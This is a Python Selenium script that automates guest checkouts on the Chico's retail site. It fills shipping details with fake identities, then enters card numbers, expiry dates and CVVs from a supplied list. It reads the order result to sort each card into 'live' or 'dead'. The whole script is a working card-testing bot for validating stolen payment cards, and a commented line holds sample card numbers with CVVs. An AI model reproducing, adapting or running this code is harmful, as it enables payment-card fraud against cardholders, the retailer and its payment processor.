import selenium
import random
import string
import time
from selenium import webdriver
from selenium.webdriver.common.action_chains import ActionChains
from selenium.webdriver import ActionChains
from selenium.webdriver.support.select import Select
from selenium.webdriver.common.keys import Keys
from selenium.common.exceptions import NoSuchElementException
from random import seed
from random import randint
from time import sleep
from captche import estadocc
from captche import updatecc
import sys, json, time
from faker import Faker

fake = Faker(['en-US', 'en_US', 'en_US', 'en-US'])
first_name=fake.first_name()
last_name=fake.last_name()
city=fake.city()
street_address=fake.street_address()
state=fake.state()
zipcode=fake.zipcode()
phone_number=fake.phone_number()
correo=fake.email()

global data
num=0
cont=0

def click_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).click()

def submit_xpath(driver,elemet):
    driver.find_element_by_xpath(elemet).submit()

def send_keys_xpath(driver,elemt,keys):
    driver.find_element_by_xpath(elemt).send_keys(keys)

def get_random_string(length):
    letters = string.ascii_lowercase
    result_str = ''.join(random.choice(letters) for i in range(length))
    return result_str

def randomnumber(inicio,fin):
    
    for _ in range(fin):
        value = randint(inicio, fin)
        return value

def iselementpresent(driver,by):
    try:
        sleep(1)
        driver.find_element_by_xpath(by);
        return True
    except NoSuchElementException:
        return False

def iselementpresent_id(driver,by):
    try:
        sleep(1)
        driver.find_element_by_id(by)
        return True
    except NoSuchElementException:
        return False

def elementdisplayed(driver,elemet):
    if driver.find_element_by_xpath(elemet).is_displayed():
        return True
    else:
        return False

def elementdisplayed_id(driver,elemet):
    if driver.find_element_by_id(elemet).is_displayed():
        return True
    else:
        return False
    

def tiempoelemento(driver,by):
    elemento=""
    tiempo=0
    while elemento=="":
        if tiempo<=30:
            if iselementpresent(driver,by):
                if driver.find_element_by_xpath(by).is_displayed():
                    elemento="ok"
        else:
            elemento="Error"
        tiempo=tiempo+1
    
    if elemento!="Error":
        return True
    else:
        return False

def restart(driver):
     global cont
     cont=1
     driver.close()
     driver.quit()
     sleep(1)
     load()

def sum():
    global num
    global cont
    num+=1
    cont+=1

    

def load():
    #print("inicio")

    contcc=0
    while contcc==0:
        resp=estadocc(data[num])
        if(resp==False):
            sumNum()
        else:
            contcc=1

    if num>=len(data):
        sys.exit(1)

    options = webdriver.ChromeOptions()
    options.add_argument("--window-size=1920,1080")
    options.add_argument("--blink-settings=imagesEnabled=false")
    options.add_argument("--incognito")
    #options.set_headless()
    driver = webdriver.Chrome(options=options)
    driver.get("https://www.chicos.com/store/category/jewelry+sale+starting+at+6+99/cat17469286/?sortOrder=lowToHigh")
    sleep(3)
    #correo="joseffernandez3"+get_random_string(5)+"@gmail.com"
    #clave=get_random_string(10)

    try:
        ##PAIS DIFERENTE A ESTDOS UNIDOS
        if iselementpresent(driver,"//*[@id='button']/button"):
            click_xpath(driver,"//*[@id='button']/button")
            sleep(1.2)
            click_xpath(driver,"//*[@id='menu-utility']/li[4]/a")
            sleep(0.5)
            ##PAIS DIFERENTE A ESTDOS UNIDOS
            if iselementpresent(driver,"//*[@id='localizationPrefSave']/div[1]/div/button"):
                click_xpath(driver,"//*[@id='localizationPrefSave']/div[1]/div/button")
                sleep(0.5);
                click_xpath(driver,"//*[@id='localizationPrefSave']/div[1]/div/div/ul/li[1]")
                sleep(0.5);
                click_xpath(driver,"//*[@id='localizationPrefSave']/div[3]/input[5]")
                sleep(0.5);

           
        if(iselementpresent_id(driver,"autoRegister-modal")):
            if(elementdisplayed_id(driver,"autoRegister-modal")):
                driver.execute_script("document.querySelector('#autoRegister-modal > div.modal-dialog > div > button').click()")
        
        sleep(2);
        producto = "//*[@id='product-" + str(randomnumber(1, 17)) + "']/article/div[1]/a[1]";
        ##SELECCIONAR PRODUCTO
        if iselementpresent(driver,producto):
            pro = driver.find_element_by_xpath(producto).get_attribute("href");
            driver.get(pro)
            sleep(1);
        else:
            restart(driver)

        #print("pagina producto")

        sleep(1)
        if iselementpresent_id(driver,"autoRegister-modal"):
            #print("modal")
            driver.execute_script("$('#autoRegister-modal').modal('hide');")
        sleep(1)
        
        #print("pagina MODAL")

        if tiempoelemento(driver,"//*[@id='add-to-bag']"):
            #print("carrito")
            submit_xpath(driver,"//*[@id='add-to-bag']")
            sleep(0.5)
            driver.get("https://www.chicos.com/store/checkout/cart.jsp")
            sleep(0.5)
        else:
            restart(driver)
            
        if tiempoelemento(driver,"//*[@id='sb-checkout-btn-bottom']"):
            click_xpath(driver,"//*[@id='sb-checkout-btn-bottom']")
            sleep(0.3)
        else:
            restart(driver)

        if tiempoelemento(driver,"//*[@id='checkout-guest']"):
            click_xpath(driver,"//*[@id='checkout-guest']")
            sleep(0.3)
        else:
            restart(driver)
        
        sleep(0.3)

        if tiempoelemento(driver,"//*[@id='shipping-first-name']"):
            send_keys_xpath(driver,"//*[@id='shipping-first-name']",first_name)
            send_keys_xpath(driver,"//*[@id='shipping-last-name']",last_name)
            send_keys_xpath(driver,"//*[@id='shipping-email']",correo)
            send_keys_xpath(driver,"//*[@id='shipping-phoneNumber']","21345698"+str(randomnumber(1,9))+str(randomnumber(1,9)))
            sleep(0.3)
            send_keys_xpath(driver,"//*[@id='shipping-street-address']","Street " + str(randomnumber(20, 80)))
            send_keys_xpath(driver,"//*[@id='shipping-apt-unit-suite']",str(randomnumber(8, 59)))
            send_keys_xpath(driver,"//*[@id='shipping-city']","NEW YORK")
            click_xpath(driver,"//*[@id='checkout-shipping-address']/div/div[1]/form/div[3]/div[4]/div[2]/div/div/div/button")
            sleep(0.5)
            click_xpath(driver,"//*[@id='checkout-shipping-address']/div/div[1]/form/div[3]/div[4]/div[2]/div/div/div/div/ul/li[34]")
            sleep(0.2)
            send_keys_xpath(driver,"//*[@id='shipping-zip-code']","10001")
            sleep(0.3)
            click_xpath(driver,"//*[@id='checkout-shipping-address']/div/div[1]/form/div[4]/div[2]/button")
            sleep(0.3)
            if tiempoelemento(driver,"//*[@id='modal-address-verify-modal']/div[2]/div/div[3]/button[1]"):
                click_xpath(driver,"//*[@id='modal-address-verify-modal']/div[2]/div/div[3]/button[1]")
            else:
                restart(driver)
                
            sleep(1)
        else:
            restart(driver)
        
        if tiempoelemento(driver,"//*[@id='checkout-shipping-options']/div/div[1]/form/div[3]/div[2]/button"):
            click_xpath(driver,"//*[@id='checkout-shipping-options']/div/div[1]/form/div[3]/div[2]/button")
            sleep(1)
        else:
            restart(driver)
        
        if tiempoelemento(driver,"//*[@id='eProtect-iframe']"):
            pagar(driver)
        else:
            restart(driver)

    except Exception as ex:
        #print(str(ex))
        restart(driver)

def test_func(x):
    return x + 1

def sumNum():
    global num
    num+=1

def pagar(driver):
    try:
       #print("pagaaaar")
       contcc=0
       while contcc==0:
           resp=estadocc(data[num])
           if(resp==False):
               sumNum()
           else:
               contcc=1
       if(num>=len(data)):
           sys.exit(1)
       if num<len(data):
           if cont<3:
               datos = data[num].split('|');
               cc=datos[0]
               mes=datos[1]
               anio=datos[2]
               ccv=datos[3]
               driver.switch_to.frame(driver.find_element_by_xpath("//*[@id='eProtect-iframe']"))
               sleep(0.8)
               send_keys_xpath(driver,"//*[@id='accountNumber']",cc)
               sleep(0.3)
               select = Select(driver.find_element_by_xpath("//*[@id='expMonth']"))
               select.select_by_value(mes)
               sleep(0.3)
               selectanio = Select(driver.find_element_by_xpath("//*[@id='expYear']"))
               selectanio.select_by_visible_text(anio)
               sleep(0.3)
               if len(ccv)==3:
                   send_keys_xpath(driver,"//*[@id='cvv']",'000')
               if len(ccv)==4:
                   send_keys_xpath(driver,"//*[@id='cvv']",'0000')
               sleep(0.3)
               driver.switch_to.parent_frame()
               sleep(1)
               click_xpath(driver,"//*[@id='checkout-payment-options']/div/div[4]/div[3]/div/form/div[4]/div[2]/button[2]")
               sleep(0.3)
               if tiempoelemento(driver,"//*[@id='checkout-commit-order']/div/div/form/div[2]/div[2]/button"):
                   submit_xpath(driver,"//*[@id='checkout-commit-order']/div/div/form/div[2]/div[2]/button")
                   sleep(0.3)
               else:
                   restart(driver)

               sleep(6)

               if confirmar(driver):
                   updatecc(data[num],"live")
                   print("live "+str(data[num]))
                   sum()
                   restart(driver);
               else:
                   updatecc(data[num],"dead")
                   print("dead "+str(data[num]))
                   sum()
                   pagar(driver)
           else:
               restart(driver)
       else:
           sys.exit(1)

    except Exception as ex:
        print(str(ex))
        restart(driver)


def confirmar(driver):
    estado = "";
    resp = False;
    tiempo = 0;

    while estado=="":
        if tiempo<30:

            if iselementpresent(driver,"//*[@id='skip-nav']/div/div/div/div[1]/div/div/p[1]"):
                if elementdisplayed(driver,"//*[@id='skip-nav']/div/div/div/div[1]/div/div/p[1]"):
                    if driver.find_element_by_xpath("//*[@id='skip-nav']/div/div/div/div[1]/div/div/p[1]").text != "" :
                        estado = "live";

            if iselementpresent(driver,"//*[@id='extole-js-panel-email']/form/div[1]/div[1]/div/ul/li[1]/span"):
                if elementdisplayed(driver,"//*[@id='extole-js-panel-email']/form/div[1]/div[1]/div/ul/li[1]/span"):
                    if driver.find_element_by_xpath("//*[@id='extole-js-panel-email']/form/div[1]/div[1]/div/ul/li[1]/span").text != "" :
                        estado = "live";
                        
            if iselementpresent(driver,"//*[@id='checkout-commit-order']/div/div/form/div[2]/div[2]/button"):
                if elementdisplayed(driver,"//*[@id='checkout-commit-order']/div/div/form/div[2]/div[2]/button"):
                    estado = "dead"

            
            
        else:
            estado = "error";
        tiempo=tiempo+1

    if estado=="dead":
        sleep(1)
        driver.execute_script("document.querySelector('#checkout-payment-options > div > div.section-review-header.row.row-tight > div.col-xs-5.section-review-change-wrapper > a').click();")
        sleep(2)
        return False

    if estado=="live":
        return True

    if estado=="error":
        restart(driver)
        return False



try:
    data = (sys.argv[1])
    #data="[ 5422582004608580|05|2025|166 , 5523140001001057|01|2024|644 , 5111380100767442|06|2022|502 ]"
   
except:
    print ('ERROR')
    sys.exit(1)
data= (data.replace("[",""))
data= (data.replace("]",""))
data= (data.replace(" ",""))

data=data.split(",")
# for a in range(0,len(data)):
#     print(data[a])

load()









